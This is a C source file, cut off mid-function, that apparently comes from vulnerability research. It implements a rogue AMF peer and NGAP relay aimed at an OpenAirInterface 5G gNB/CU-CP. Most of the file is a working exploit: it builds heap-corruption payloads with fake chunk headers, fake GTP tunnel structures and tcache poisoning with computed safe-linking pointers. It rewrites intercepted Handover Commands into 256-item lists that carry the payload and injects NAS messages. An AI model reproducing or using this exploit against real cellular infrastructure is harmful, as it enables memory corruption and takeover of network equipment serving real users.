/*
 * Minimal external AMF-side SCTP peer for an unmodified OAI gNB/CU-CP.
 *
 * Stage 1:
 *   - listen on SCTP/38412;
 *   - accept the association initiated by OAI;
 *   - decode and print the received NGAP-PDU;
 *   - send a valid NG Setup Response on stream 0 with PPID 60.
 *
 * Later exploit packets should be added to this process so every byte reaches
 * OAI through the network.  This program does not link to or call OAI handler
 * code; it only reuses the generated ASN.1 codec to produce wire messages.
 */

#include <arpa/inet.h>
#include <errno.h>
#include <netinet/in.h>
#include <netinet/sctp.h>
#include <poll.h>
#include <signal.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

#include "NGAP_AMFPointer.h"
#include "NGAP_AMFRegionID.h"
#include "NGAP_AMFSetID.h"
#include "NGAP_DownlinkNASTransport.h"
#include "NGAP_GTPTunnel.h"
#include "NGAP_HandoverCommand.h"
#include "NGAP_HandoverCommandTransfer.h"
#include "NGAP_HandoverType.h"
#include "NGAP_InitiatingMessage.h"
#include "NGAP_NGAP-PDU.h"
#include "NGAP_NGSetupResponse.h"
#include "NGAP_PDUSessionResourceHandoverItem.h"
#include "NGAP_PLMNSupportItem.h"
#include "NGAP_ProcedureCode.h"
#include "NGAP_ProtocolIE-Field.h"
#include "NGAP_ProtocolIE-ID.h"
#include "NGAP_ServedGUAMIItem.h"
#include "NGAP_SliceSupportItem.h"
#include "NGAP_SuccessfulOutcome.h"
#include "NGAP_TargetNGRANNode-ToSourceNGRANNode-TransparentContainer.h"
#include "NGAP_UPTransportLayerInformation.h"
#include "NGAP_UnsuccessfulOutcome.h"
#include "INTEGER.h"
#include "aper_decoder.h"
#include "aper_encoder.h"
#include "asn_SEQUENCE_OF.h"
#include "uper_encoder.h"

enum {
  NGAP_PORT = 38412,
  NGAP_PPID = 60,
  MAX_PDU = 65536,
};

static volatile sig_atomic_t stop_requested;

static void stop_handler(int signal_number)
{
  (void)signal_number;
  stop_requested = 1;
}

static void *xcalloc(size_t count, size_t size)
{
  void *pointer = calloc(count, size);
  if (!pointer) {
    perror("calloc");
    exit(EXIT_FAILURE);
  }
  return pointer;
}

static void set_octets(OCTET_STRING_t *string,
                       const void *bytes, size_t size)
{
  string->buf = xcalloc(size ? size : 1, 1);
  memcpy(string->buf, bytes, size);
  string->size = size;
}

static void set_bits(BIT_STRING_t *string, const void *bytes,
                     size_t size, int bits_unused)
{
  string->buf = xcalloc(size ? size : 1, 1);
  memcpy(string->buf, bytes, size);
  string->size = size;
  string->bits_unused = bits_unused;
}

static void add_setup_ie(NGAP_NGSetupResponse_t *response,
                         NGAP_NGSetupResponseIEs_t *ie)
{
  if (ASN_SEQUENCE_ADD(&response->protocolIEs.list, ie) != 0) {
    fprintf(stderr, "ASN_SEQUENCE_ADD failed\n");
    exit(EXIT_FAILURE);
  }
}

static void *build_ng_setup_response(size_t *encoded_size)
{
  static const uint8_t plmn_208_99[3] = {0x02, 0xf8, 0x99};
  static const uint8_t region_id[1] = {0x00};
  static const uint8_t set_id[2] = {0x00, 0x00};
  static const uint8_t pointer_id[1] = {0x00};
  static const uint8_t sst[1] = {0x01};
  static const char amf_name[] = "packet-test-amf";

  NGAP_NGAP_PDU_t pdu = {0};
  pdu.present = NGAP_NGAP_PDU_PR_successfulOutcome;
  pdu.choice.successfulOutcome =
      xcalloc(1, sizeof(*pdu.choice.successfulOutcome));

  NGAP_SuccessfulOutcome_t *outcome = pdu.choice.successfulOutcome;
  outcome->procedureCode = NGAP_ProcedureCode_id_NGSetup;
  outcome->criticality = NGAP_Criticality_reject;
  outcome->value.present =
      NGAP_SuccessfulOutcome__value_PR_NGSetupResponse;

  NGAP_NGSetupResponse_t *response =
      &outcome->value.choice.NGSetupResponse;

  NGAP_NGSetupResponseIEs_t *name_ie =
      xcalloc(1, sizeof(*name_ie));
  name_ie->id = NGAP_ProtocolIE_ID_id_AMFName;
  name_ie->criticality = NGAP_Criticality_reject;
  name_ie->value.present =
      NGAP_NGSetupResponseIEs__value_PR_AMFName;
  set_octets(&name_ie->value.choice.AMFName,
             amf_name, sizeof(amf_name) - 1);
  add_setup_ie(response, name_ie);

  NGAP_NGSetupResponseIEs_t *guami_ie =
      xcalloc(1, sizeof(*guami_ie));
  guami_ie->id = NGAP_ProtocolIE_ID_id_ServedGUAMIList;
  guami_ie->criticality = NGAP_Criticality_reject;
  guami_ie->value.present =
      NGAP_NGSetupResponseIEs__value_PR_ServedGUAMIList;
  NGAP_ServedGUAMIItem_t *guami =
      xcalloc(1, sizeof(*guami));
  set_octets(&guami->gUAMI.pLMNIdentity,
             plmn_208_99, sizeof(plmn_208_99));
  set_bits(&guami->gUAMI.aMFRegionID,
           region_id, sizeof(region_id), 0);
  set_bits(&guami->gUAMI.aMFSetID,
           set_id, sizeof(set_id), 6);
  set_bits(&guami->gUAMI.aMFPointer,
           pointer_id, sizeof(pointer_id), 2);
  if (ASN_SEQUENCE_ADD(
          &guami_ie->value.choice.ServedGUAMIList.list, guami) != 0)
    exit(EXIT_FAILURE);
  add_setup_ie(response, guami_ie);

  NGAP_NGSetupResponseIEs_t *capacity_ie =
      xcalloc(1, sizeof(*capacity_ie));
  capacity_ie->id = NGAP_ProtocolIE_ID_id_RelativeAMFCapacity;
  capacity_ie->criticality = NGAP_Criticality_ignore;
  capacity_ie->value.present =
      NGAP_NGSetupResponseIEs__value_PR_RelativeAMFCapacity;
  capacity_ie->value.choice.RelativeAMFCapacity = 255;
  add_setup_ie(response, capacity_ie);

  NGAP_NGSetupResponseIEs_t *plmn_ie =
      xcalloc(1, sizeof(*plmn_ie));
  plmn_ie->id = NGAP_ProtocolIE_ID_id_PLMNSupportList;
  plmn_ie->criticality = NGAP_Criticality_reject;
  plmn_ie->value.present =
      NGAP_NGSetupResponseIEs__value_PR_PLMNSupportList;

  NGAP_PLMNSupportItem_t *plmn = xcalloc(1, sizeof(*plmn));
  set_octets(&plmn->pLMNIdentity, plmn_208_99, sizeof(plmn_208_99));
  NGAP_SliceSupportItem_t *slice = xcalloc(1, sizeof(*slice));
  set_octets(&slice->s_NSSAI.sST, sst, sizeof(sst));
  if (ASN_SEQUENCE_ADD(&plmn->sliceSupportList.list, slice) != 0)
    exit(EXIT_FAILURE);
  if (ASN_SEQUENCE_ADD(
          &plmn_ie->value.choice.PLMNSupportList.list, plmn) != 0)
    exit(EXIT_FAILURE);
  add_setup_ie(response, plmn_ie);

  void *encoded = NULL;
  ssize_t size =
      aper_encode_to_new_buffer(&asn_DEF_NGAP_NGAP_PDU,
                                NULL, &pdu, &encoded);
  if (size <= 0 || !encoded) {
    fprintf(stderr, "failed to encode NG Setup Response\n");
    exit(EXIT_FAILURE);
  }
  *encoded_size = (size_t)size;
  ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_NGAP_NGAP_PDU, &pdu);
  return encoded;
}

static uint8_t hex_nibble(char character)
{
  if (character >= '0' && character <= '9')
    return (uint8_t)(character - '0');
  if (character >= 'a' && character <= 'f')
    return (uint8_t)(character - 'a' + 10);
  if (character >= 'A' && character <= 'F')
    return (uint8_t)(character - 'A' + 10);
  fprintf(stderr, "invalid hex character: %c\n", character);
  exit(EXIT_FAILURE);
}

static uint8_t *decode_hex(const char *hex, size_t *size)
{
  size_t length = strlen(hex);
  if ((length & 1) != 0) {
    fprintf(stderr, "hex input must contain an even number of digits\n");
    exit(EXIT_FAILURE);
  }
  *size = length / 2;
  uint8_t *bytes = xcalloc(*size ? *size : 1, 1);
  for (size_t i = 0; i < *size; ++i)
    bytes[i] = (uint8_t)((hex_nibble(hex[i * 2]) << 4)
                         | hex_nibble(hex[i * 2 + 1]));
  return bytes;
}

static void patch_u32(uint8_t *buffer, size_t size,
                      size_t offset, uint32_t value)
{
  if (offset > size || size - offset < sizeof(value)) {
    fprintf(stderr, "layout patch offset %#zx is out of range\n", offset);
    exit(EXIT_FAILURE);
  }
  memcpy(buffer + offset, &value, sizeof(value));
}

static void patch_u64(uint8_t *buffer, size_t size,
                      size_t offset, uint64_t value)
{
  if (offset > size || size - offset < sizeof(value)) {
    fprintf(stderr, "layout patch offset %#zx is out of range\n", offset);
    exit(EXIT_FAILURE);
  }
  memcpy(buffer + offset, &value, sizeof(value));
}

static uint8_t *build_layout_free_address(uintptr_t arena_base,
                                          size_t rrc_size,
                                          size_t *address_size)
{
  enum { LAYOUT_ADDRESS_SIZE = 3904 };
  uint8_t *address = xcalloc(LAYOUT_ADDRESS_SIZE, 1);

  uintptr_t copy_destination;
  if (rrc_size == 1)
    copy_destination = arena_base + 0x3277d;
  else if (rrc_size == 8)
    copy_destination = arena_base + 0x327ad;
  else {
    fprintf(stderr,
            "layout-free mode supports 1-byte or 8-byte RRC data\n");
    exit(EXIT_FAILURE);
  }

  uintptr_t first_chunk = copy_destination + 0x43;
  uintptr_t leaked_root = first_chunk + 0x10;
  uintptr_t fake_up = first_chunk + 0x50;
  uintptr_t fake_gtp = first_chunk + 0x80;
  uintptr_t live_root = arena_base + 0x32e60;

  /* Chunk headers for a leaked root, its UP CHOICE, and its GTP tunnel. */
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            first_chunk + 8 - copy_destination, 0x45);
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            fake_up - 8 - copy_destination, 0x35);
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            fake_gtp - 8 - copy_destination, 0x85);
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            first_chunk + 0xf8 - copy_destination, 0x45);

  /* Fake UPTransportLayerInformation and GTPTunnel. */
  patch_u32(address, LAYOUT_ADDRESS_SIZE,
            fake_up - copy_destination, 1);
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            fake_up + 8 - copy_destination, fake_gtp);

  /*
   * Cleanup frees the distinct valid leaked root chunk through the fake
   * GTPTunnel's TransportLayerAddress.buf member.
   */
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            fake_gtp - copy_destination, leaked_root);

  /* Live final HandoverCommandTransfer at arena_base + 0x32e60. */
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            live_root - 8 - copy_destination, 0x45);
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            live_root - copy_destination, fake_up);
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            live_root + 0x38 - copy_destination, 0x35);

  /*
   * Poison the size-0x20 tcache chain:
   *   head -> selected target -> original next -> original third.
   * APER first uses the selected target for its temporary RRC buffer.  After
   * that buffer is freed, create_byte_array() can reclaim the same entry for
   * the persistent handoverCommand.
   */
  uintptr_t tcache_head = arena_base + 0x32f50;
  uintptr_t tcache_next = arena_base + 0x32f70;
  uintptr_t tcache_third = arena_base + 0x0f3d0;
  uintptr_t allocation_target = arena_base + 0x33000;
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            tcache_head - 8 - copy_destination, 0x25);
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            tcache_next - 8 - copy_destination, 0x25);
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            tcache_next + 0x18 - copy_destination, 0x25);
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            tcache_head - copy_destination,
            allocation_target ^ (tcache_head >> 12));
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            allocation_target - copy_destination,
            tcache_next ^ (allocation_target >> 12));
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            tcache_next - copy_destination,
            tcache_third ^ (tcache_next >> 12));
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            allocation_target - 8 - copy_destination, 0x25);
  patch_u64(address, LAYOUT_ADDRESS_SIZE,
            allocation_target + 0x18 - copy_destination, 0x25);

  address[LAYOUT_ADDRESS_SIZE - 1] = 0x41;
  *address_size = LAYOUT_ADDRESS_SIZE;
  return address;
}

static void add_handover_ie(NGAP_HandoverCommand_t *command,
                            NGAP_HandoverCommandIEs_t *ie)
{
  if (ASN_SEQUENCE_ADD(&command->protocolIEs.list, ie) != 0) {
    fprintf(stderr, "ASN_SEQUENCE_ADD failed\n");
    exit(EXIT_FAILURE);
  }
}

static void add_downlink_nas_ie(NGAP_DownlinkNASTransport_t *message,
                                NGAP_DownlinkNASTransport_IEs_t *ie)
{
  if (ASN_SEQUENCE_ADD(&message->protocolIEs.list, ie) != 0) {
    fprintf(stderr, "ASN_SEQUENCE_ADD failed\n");
    exit(EXIT_FAILURE);
  }
}

static void *build_downlink_nas_transport(uint64_t amf_id, uint32_t ran_id,
                                          const uint8_t *nas,
                                          size_t nas_size,
                                          size_t *encoded_size)
{
  NGAP_NGAP_PDU_t pdu = {0};
  pdu.present = NGAP_NGAP_PDU_PR_initiatingMessage;
  pdu.choice.initiatingMessage =
      xcalloc(1, sizeof(*pdu.choice.initiatingMessage));

  NGAP_InitiatingMessage_t *initiating = pdu.choice.initiatingMessage;
  initiating->procedureCode = NGAP_ProcedureCode_id_DownlinkNASTransport;
  initiating->criticality = NGAP_Criticality_ignore;
  initiating->value.present =
      NGAP_InitiatingMessage__value_PR_DownlinkNASTransport;

  NGAP_DownlinkNASTransport_t *message =
      &initiating->value.choice.DownlinkNASTransport;

  NGAP_DownlinkNASTransport_IEs_t *amf_ie =
      xcalloc(1, sizeof(*amf_ie));
  amf_ie->id = NGAP_ProtocolIE_ID_id_AMF_UE_NGAP_ID;
  amf_ie->criticality = NGAP_Criticality_reject;
  amf_ie->value.present =
      NGAP_DownlinkNASTransport_IEs__value_PR_AMF_UE_NGAP_ID;
  if (asn_uint642INTEGER(&amf_ie->value.choice.AMF_UE_NGAP_ID,
                        amf_id) != 0)
    exit(EXIT_FAILURE);
  add_downlink_nas_ie(message, amf_ie);

  NGAP_DownlinkNASTransport_IEs_t *ran_ie =
      xcalloc(1, sizeof(*ran_ie));
  ran_ie->id = NGAP_ProtocolIE_ID_id_RAN_UE_NGAP_ID;
  ran_ie->criticality = NGAP_Criticality_reject;
  ran_ie->value.present =
      NGAP_DownlinkNASTransport_IEs__value_PR_RAN_UE_NGAP_ID;
  ran_ie->value.choice.RAN_UE_NGAP_ID = ran_id;
  add_downlink_nas_ie(message, ran_ie);

  NGAP_DownlinkNASTransport_IEs_t *nas_ie =
      xcalloc(1, sizeof(*nas_ie));
  nas_ie->id = NGAP_ProtocolIE_ID_id_NAS_PDU;
  nas_ie->criticality = NGAP_Criticality_reject;
  nas_ie->value.present =
      NGAP_DownlinkNASTransport_IEs__value_PR_NAS_PDU;
  set_octets(&nas_ie->value.choice.NAS_PDU, nas, nas_size);
  add_downlink_nas_ie(message, nas_ie);

  void *encoded = NULL;
  ssize_t size =
      aper_encode_to_new_buffer(&asn_DEF_NGAP_NGAP_PDU,
                                NULL, &pdu, &encoded);
  if (size <= 0 || !encoded) {
    fprintf(stderr, "failed to encode Downlink NAS Transport\n");
    exit(EXIT_FAILURE);
  }
  *encoded_size = (size_t)size;
  ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_NGAP_NGAP_PDU, &pdu);
  return encoded;
}

static void encode_handover_transfer(const uint8_t *address,
                                     size_t address_size,
                                     OCTET_STRING_t *output)
{
  static uint8_t teid_bytes[4] = {0x11, 0x22, 0x33, 0x44};
  NGAP_GTPTunnel_t tunnel = {0};
  tunnel.transportLayerAddress.buf = (uint8_t *)address;
  tunnel.transportLayerAddress.size = address_size;
  tunnel.transportLayerAddress.bits_unused = 0;
  tunnel.gTP_TEID.buf = teid_bytes;
  tunnel.gTP_TEID.size = sizeof(teid_bytes);

  NGAP_UPTransportLayerInformation_t information = {
      .present = NGAP_UPTransportLayerInformation_PR_gTPTunnel,
  };
  information.choice.gTPTunnel = &tunnel;

  NGAP_HandoverCommandTransfer_t transfer = {
      .dLForwardingUP_TNLInformation = &information,
  };
  void *encoded = NULL;
  ssize_t encoded_size =
      uper_encode_to_new_buffer(&asn_DEF_NGAP_HandoverCommandTransfer,
                                NULL, &transfer, &encoded);
  if (encoded_size <= 0 || !encoded) {
    fprintf(stderr, "failed to encode HandoverCommandTransfer\n");
    exit(EXIT_FAILURE);
  }
  output->buf = encoded;
  output->size = (size_t)encoded_size;
}

static void *build_handover_command(uint64_t amf_id, uint32_t ran_id,
                                    const uint8_t *rrc, size_t rrc_size,
                                    const uint8_t *address,
                                    size_t address_size,
                                    unsigned list_count,
                                    unsigned malformed_prefix_count,
                                    size_t *encoded_size)
{
  NGAP_TargetNGRANNode_ToSourceNGRANNode_TransparentContainer_t
      transparent = {0};
  transparent.rRCContainer.buf = (uint8_t *)rrc;
  transparent.rRCContainer.size = rrc_size;
  void *transparent_encoded = NULL;
  ssize_t transparent_size =
      aper_encode_to_new_buffer(
          &asn_DEF_NGAP_TargetNGRANNode_ToSourceNGRANNode_TransparentContainer,
          NULL, &transparent, &transparent_encoded);
  if (transparent_size <= 0 || !transparent_encoded) {
    fprintf(stderr, "failed to encode transparent container\n");
    exit(EXIT_FAILURE);
  }

  NGAP_NGAP_PDU_t pdu = {0};
  pdu.present = NGAP_NGAP_PDU_PR_successfulOutcome;
  pdu.choice.successfulOutcome =
      xcalloc(1, sizeof(*pdu.choice.successfulOutcome));
  NGAP_SuccessfulOutcome_t *outcome = pdu.choice.successfulOutcome;
  outcome->procedureCode = NGAP_ProcedureCode_id_HandoverPreparation;
  outcome->criticality = NGAP_Criticality_reject;
  outcome->value.present =
      NGAP_SuccessfulOutcome__value_PR_HandoverCommand;
  NGAP_HandoverCommand_t *command =
      &outcome->value.choice.HandoverCommand;

  NGAP_HandoverCommandIEs_t *amf_ie = xcalloc(1, sizeof(*amf_ie));
  amf_ie->id = NGAP_ProtocolIE_ID_id_AMF_UE_NGAP_ID;
  amf_ie->criticality = NGAP_Criticality_reject;
  amf_ie->value.present =
      NGAP_HandoverCommandIEs__value_PR_AMF_UE_NGAP_ID;
  if (asn_uint642INTEGER(&amf_ie->value.choice.AMF_UE_NGAP_ID,
                        amf_id) != 0)
    exit(EXIT_FAILURE);
  add_handover_ie(command, amf_ie);

  NGAP_HandoverCommandIEs_t *ran_ie = xcalloc(1, sizeof(*ran_ie));
  ran_ie->id = NGAP_ProtocolIE_ID_id_RAN_UE_NGAP_ID;
  ran_ie->criticality = NGAP_Criticality_reject;
  ran_ie->value.present =
      NGAP_HandoverCommandIEs__value_PR_RAN_UE_NGAP_ID;
  ran_ie->value.choice.RAN_UE_NGAP_ID = ran_id;
  add_handover_ie(command, ran_ie);

  NGAP_HandoverCommandIEs_t *type_ie = xcalloc(1, sizeof(*type_ie));
  type_ie->id = NGAP_ProtocolIE_ID_id_HandoverType;
  type_ie->criticality = NGAP_Criticality_reject;
  type_ie->value.present =
      NGAP_HandoverCommandIEs__value_PR_HandoverType;
  type_ie->value.choice.HandoverType = NGAP_HandoverType_intra5gs;
  add_handover_ie(command, type_ie);

  if (address && address_size) {
    static const uint8_t normal_address[4] = {127, 0, 0, 1};
    if (list_count == 1) {
      /*
       * Match the state reached by the 256-item packet: the generated UPER
       * encoder produces a different extensible-length form before it has
       * encoded one ordinary constrained address.
       */
      OCTET_STRING_t primer = {0};
      encode_handover_transfer(normal_address, sizeof(normal_address),
                               &primer);
      free(primer.buf);
    }

    NGAP_HandoverCommandIEs_t *list_ie =
        xcalloc(1, sizeof(*list_ie));
    list_ie->id =
        NGAP_ProtocolIE_ID_id_PDUSessionResourceHandoverList;
    list_ie->criticality = NGAP_Criticality_ignore;
    list_ie->value.present =
        NGAP_HandoverCommandIEs__value_PR_PDUSessionResourceHandoverList;

    for (unsigned index = 0; index < list_count; ++index) {
      NGAP_PDUSessionResourceHandoverItem_t *item =
          xcalloc(1, sizeof(*item));
      item->pDUSessionID =
          list_count == 256 ? index : index + 1;
      if (index < malformed_prefix_count) {
        static const uint8_t malformed_transfer = 0x40;
        set_octets(&item->handoverCommandTransfer,
                   &malformed_transfer, sizeof(malformed_transfer));
      } else if (index + 1 == list_count) {
        encode_handover_transfer(address, address_size,
                                 &item->handoverCommandTransfer);
      } else {
        encode_handover_transfer(normal_address,
                                 sizeof(normal_address),
                                 &item->handoverCommandTransfer);
      }
      if (ASN_SEQUENCE_ADD(
              &list_ie->value.choice.PDUSessionResourceHandoverList.list,
              item) != 0)
        exit(EXIT_FAILURE);
    }
    add_handover_ie(command, list_ie);
  }

  NGAP_HandoverCommandIEs_t *container_ie =
      xcalloc(1, sizeof(*container_ie));
  container_ie->id =
      NGAP_ProtocolIE_ID_id_TargetToSource_TransparentContainer;
  container_ie->criticality = NGAP_Criticality_reject;
  container_ie->value.present =
      NGAP_HandoverCommandIEs__value_PR_TargetToSource_TransparentContainer;
  set_octets(&container_ie->value.choice.TargetToSource_TransparentContainer,
             transparent_encoded, (size_t)transparent_size);
  free(transparent_encoded);
  add_handover_ie(command, container_ie);

  void *encoded = NULL;
  ssize_t size =
      aper_encode_to_new_buffer(&asn_DEF_NGAP_NGAP_PDU,
                                NULL, &pdu, &encoded);
  if (size <= 0 || !encoded) {
    fprintf(stderr, "failed to encode Handover Command\n");
    exit(EXIT_FAILURE);
  }
  *encoded_size = (size_t)size;
  ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_NGAP_NGAP_PDU, &pdu);
  return encoded;
}

static void describe_pdu(const uint8_t *buffer, size_t size)
{
  NGAP_NGAP_PDU_t *pdu = NULL;
  asn_dec_rval_t result =
      aper_decode_complete(NULL, &asn_DEF_NGAP_NGAP_PDU,
                           (void **)&pdu, buffer, size);
  if (result.code != RC_OK || !pdu) {
    fprintf(stderr, "received undecodable NGAP PDU (%zu bytes)\n", size);
    return;
  }

  long procedure = -1;
  switch (pdu->present) {
    case NGAP_NGAP_PDU_PR_initiatingMessage:
      procedure = pdu->choice.initiatingMessage->procedureCode;
      break;
    case NGAP_NGAP_PDU_PR_successfulOutcome:
      procedure = pdu->choice.successfulOutcome->procedureCode;
      break;
    case NGAP_NGAP_PDU_PR_unsuccessfulOutcome:
      procedure = pdu->choice.unsuccessfulOutcome->procedureCode;
      break;
    default:
      break;
  }

  printf("received NGAP PDU: present=%d procedure=%ld bytes=%zu\n",
         pdu->present, procedure, size);
  ASN_STRUCT_FREE(asn_DEF_NGAP_NGAP_PDU, pdu);
}

static void *rewrite_handover_command(const uint8_t *buffer,
                                      size_t size,
                                      const uint8_t *address,
                                      size_t address_size,
                                      unsigned malformed_prefix_count,
                                      uint64_t *amf_id_out,
                                      uint32_t *ran_id_out,
                                      size_t *rewritten_size)
{
  NGAP_NGAP_PDU_t *pdu = NULL;
  asn_dec_rval_t decoded =
      aper_decode_complete(NULL, &asn_DEF_NGAP_NGAP_PDU,
                           (void **)&pdu, buffer, size);
  if (decoded.code != RC_OK || !pdu)
    return NULL;

  if (pdu->present != NGAP_NGAP_PDU_PR_successfulOutcome
      || !pdu->choice.successfulOutcome
      || pdu->choice.successfulOutcome->procedureCode
             != NGAP_ProcedureCode_id_HandoverPreparation
      || pdu->choice.successfulOutcome->value.present
             != NGAP_SuccessfulOutcome__value_PR_HandoverCommand) {
    ASN_STRUCT_FREE(asn_DEF_NGAP_NGAP_PDU, pdu);
    return NULL;
  }

  NGAP_HandoverCommand_t *command =
      &pdu->choice.successfulOutcome->value.choice.HandoverCommand;
  if (amf_id_out)
    *amf_id_out = 0;
  if (ran_id_out)
    *ran_id_out = 0;
  NGAP_HandoverCommandIEs_t *list_ie = NULL;
  for (int index = 0; index < command->protocolIEs.list.count; ++index) {
    NGAP_HandoverCommandIEs_t *candidate =
        command->protocolIEs.list.array[index];
    if (candidate->id == NGAP_ProtocolIE_ID_id_AMF_UE_NGAP_ID
        && amf_id_out) {
      unsigned long parsed = 0;
      if (asn_INTEGER2ulong(
              &candidate->value.choice.AMF_UE_NGAP_ID, &parsed) == 0)
        *amf_id_out = (uint64_t)parsed;
    } else if (candidate->id == NGAP_ProtocolIE_ID_id_RAN_UE_NGAP_ID
               && ran_id_out) {
      *ran_id_out =
          (uint32_t)candidate->value.choice.RAN_UE_NGAP_ID;
    }
    if (candidate->id
        == NGAP_ProtocolIE_ID_id_PDUSessionResourceHandoverList) {
      list_ie = candidate;
      break;
    }
  }

  if (!list_ie) {
    list_ie = xcalloc(1, sizeof(*list_ie));
    list_ie->id =
        NGAP_ProtocolIE_ID_id_PDUSessionResourceHandoverList;
    list_ie->criticality = NGAP_Criticality_ignore;
    list_ie->value.present =
        NGAP_HandoverCommandIEs__value_PR_PDUSessionResourceHandoverList;
    add_handover_ie(command, list_ie);
  }

  int original_count =
      list_ie->value.choice.PDUSessionResourceHandoverList.list.count;
  if (original_count < 0 || original_count > 256) {
    fprintf(stderr, "unexpected real handover-list count: %d\n",
            original_count);
    ASN_STRUCT_FREE(asn_DEF_NGAP_NGAP_PDU, pdu);
    return NULL;
  }

  static const uint8_t normal_address[4] = {127, 0, 0, 1};
  for (int index = original_count; index < 256; ++index) {
    NGAP_PDUSessionResourceHandoverItem_t *item =
        xcalloc(1, sizeof(*item));
    item->pDUSessionID = index;
    if ((unsigned)index < malformed_prefix_count) {
      static const uint8_t malformed_transfer = 0x40;
      set_octets(&item->handoverCommandTransfer,
                 &malformed_transfer, sizeof(malformed_transfer));
    } else if (index == 255) {
      encode_handover_transfer(address, address_size,
                               &item->handoverCommandTransfer);
    } else {
      encode_handover_transfer(normal_address,
                               sizeof(normal_address),
                               &item->handoverCommandTransfer);
    }
    if (ASN_SEQUENCE_ADD(
            &list_ie->value.choice.PDUSessionResourceHandoverList.list,
            item) != 0)
      exit(EXIT_FAILURE);
  }

  void *rewritten = NULL;
  ssize_t encoded_size =
      aper_encode_to_new_buffer(&asn_DEF_NGAP_NGAP_PDU,
                                NULL, pdu, &rewritten);
  ASN_STRUCT_FREE(asn_DEF_NGAP_NGAP_PDU, pdu);
  if (encoded_size <= 0 || !rewritten) {
    fprintf(stderr, "failed to re-encode relayed Handover Command\n");
    free(rewritten);
    return NULL;
  }

  *rewritten_size = (size_t)encoded_size;
  printf("replaced real Handover Command: %zu -> %zu bytes,"
         " list %d -> 256, final address=%zu bytes\n",
         size, *rewritten_size, original_count, address_size);
  return rewritten;
}

static int connect_sctp(const char *address_text)
{
  int fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
  if (fd < 0) {
    perror("socket(upstream)");
    return -1;
  }

  struct sctp_initmsg init = {
      .sinit_num_ostreams = 8,
      .sinit_max_instreams = 8,
      .sinit_max_attempts = 4,
  };
  if (setsockopt(fd, IPPROTO_SCTP, SCTP_INITMSG,
                 &init, sizeof(init)) != 0) {
    perror("setsockopt(upstream SCTP_INITMSG)");
    close(fd);
    return -1;
  }

  struct sockaddr_in address = {
      .sin_family = AF_INET,
      .sin_port = htons(NGAP_PORT),
  };
  if (inet_pton(AF_INET, address_text, &address.sin_addr) != 1) {
    fprintf(stderr, "invalid upstream address: %s\n", address_text);
    close(fd);
    return -1;
  }
  if (connect(fd, (struct sockaddr *)&address, sizeof(address)) != 0) {
    perror("connect(upstream)");
    close(fd);
    return -1;
  }
  return fd;
}

static int relay_associations(int ran_fd, int amf_fd,
                              const uint8_t *replacement_address,
                              size_t replacement_address_size,
                              unsigned malformed_prefix_count,
                              const uint8_t *nas1,
                              size_t nas1_size,
                              const uint8_t *nas2,
                              size_t nas2_size)
{
  struct pollfd descriptors[2] = {
      {.fd = ran_fd, .events = POLLIN},
      {.fd = amf_fd, .events = POLLIN},
  };
  uint8_t buffer[MAX_PDU];

  while (!stop_requested) {
    int ready = poll(descriptors, 2, -1);
    if (ready < 0) {
      if (errno == EINTR)
        continue;
      perror("poll");
      return -1;
    }

    for (int source_index = 0; source_index < 2; ++source_index) {
      if (!(descriptors[source_index].revents & POLLIN))
        continue;

      int source_fd = descriptors[source_index].fd;
      int destination_fd = descriptors[1 - source_index].fd;
      struct sctp_sndrcvinfo info = {0};
      int flags = 0;
      int received =
          sctp_recvmsg(source_fd, buffer, sizeof(buffer),
                       NULL, NULL, &info, &flags);
      if (received == 0)
        return 0;
      if (received < 0) {
        if (errno == EINTR)
          continue;
        perror("sctp_recvmsg(relay)");
        return -1;
      }
      if (flags & MSG_NOTIFICATION) {
        fprintf(stderr, "ignored SCTP notification from %s side\n",
                source_index == 0 ? "RAN" : "AMF");
        continue;
      }

      const void *outgoing = buffer;
      size_t outgoing_size = (size_t)received;
      void *rewritten = NULL;
      uint64_t handover_amf_id = 0;
      uint32_t handover_ran_id = 0;
      if (source_index == 1 && replacement_address) {
        rewritten =
            rewrite_handover_command(buffer, (size_t)received,
                                     replacement_address,
                                     replacement_address_size,
                                     malformed_prefix_count,
                                     &handover_amf_id,
                                     &handover_ran_id,
                                     &outgoing_size);
        if (rewritten)
          outgoing = rewritten;
      }

      int sent =
          sctp_sendmsg(destination_fd, outgoing, outgoing_size,
                       NULL, 0, htonl(NGAP_PPID), 0,
                       info.sinfo_stream, 0, 0);
      free(rewritten);
      if (sent < 0 || (size_t)sent != outgoing_size) {
        perror("sctp_sendmsg(relay)");
        return -1;
      }

      printf("relayed %s -> %s: stream=%u ppid=%u bytes=%zu\n",
             source_index == 0 ? "RAN" : "AMF",
             source_index == 0 ? "AMF" : "RAN",
             info.sinfo_stream, NGAP_PPID, outgoing_size);
      fflush(stdout);

      if (rewritten && nas1 && nas2
          && handover_amf_id != 0) {
        const uint8_t *nas_payloads[2] = {nas1, nas2};
        size_t nas_sizes[2] = {nas1_size, nas2_size};
        for (size_t nas_index = 0; nas_index < 2; ++nas_index) {
          size_t nas_pdu_size = 0;
          void *nas_pdu =
              build_downlink_nas_transport(handover_amf_id,
                                           handover_ran_id,
                                           nas_payloads[nas_index],
                                           nas_sizes[nas_index],
                                           &nas_pdu_size);
          int nas_sent =
              sctp_sendmsg(destination_fd, nas_pdu, nas_pdu_size,
                           NULL, 0, htonl(NGAP_PPID), 0,
                           info.sinfo_stream, 0, 0);
